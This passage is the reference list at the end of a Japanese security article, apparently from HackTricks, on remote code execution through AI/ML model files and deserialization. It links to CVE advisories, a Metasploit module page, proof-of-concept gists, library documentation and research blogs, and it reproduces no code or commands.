- [3] [Rapid7 Metasploitモジュールのドキュメント](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – torch.loadのセキュリティ上の考慮事項](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [ZDIブログ – CVE-2025-23298：NVIDIA Merlinでリモートコード実行を実現](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [ZDIアドバイザリ：ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Transformers4Recの修正コミット b7eaea5（PR #802）](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [修正前の脆弱なローダー（gist）](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [悪意のあるチェックポイントのPoC（gist）](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [修正後のローダー（gist）](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Hugging Faceのトランスフォーマー](https://github.com/huggingface/transformers)
- [12] [Unit 42 – 最新のAI/ML形式およびライブラリを介したリモートコード実行](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Hydra instantiateのドキュメント](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Hydraのブロックリスト追加コミット（RCEに関する警告）](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – SQLiからRCEへ：LangGraphのチェックポインターを悪用](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Archive Slipのバグを高額なAI/MLバグ報奨金案件へと発展させる](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [SnykのアドバイザリとPyFuncの概念実証 – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [MLflow ソース – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – アーティファクトのダウンロードおよびアップロードエンドポイント](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: スマート採用](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Binarly MLTracer 静的スキャナー回避の分類体系](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – MLTracer による悪意のあるモデルの検出](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [PyTorch ストレージの `_load_from_bytes` 実装](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [CPython pickle の `find_class` 互換性マッピング](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [CPython `_compat_pickle` のインポートマッピング](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [PyTorch torch.load API](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Nginx HTTP アクセスモジュール：最初に一致した allow/deny ルール](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
